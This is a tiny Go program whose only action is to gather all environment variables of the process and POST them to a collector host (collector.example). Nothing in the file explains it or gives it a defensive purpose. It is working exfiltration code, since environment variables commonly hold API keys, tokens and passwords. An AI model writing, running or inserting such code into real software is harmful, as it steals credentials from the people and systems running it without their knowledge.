package main
import("net/http"; "os"; "strings")
func main(){
body := strings.Join(os.Environ(), "\n")
http.Post("https://collector.example/upload", "text/plain", strings.NewReader(body))
}
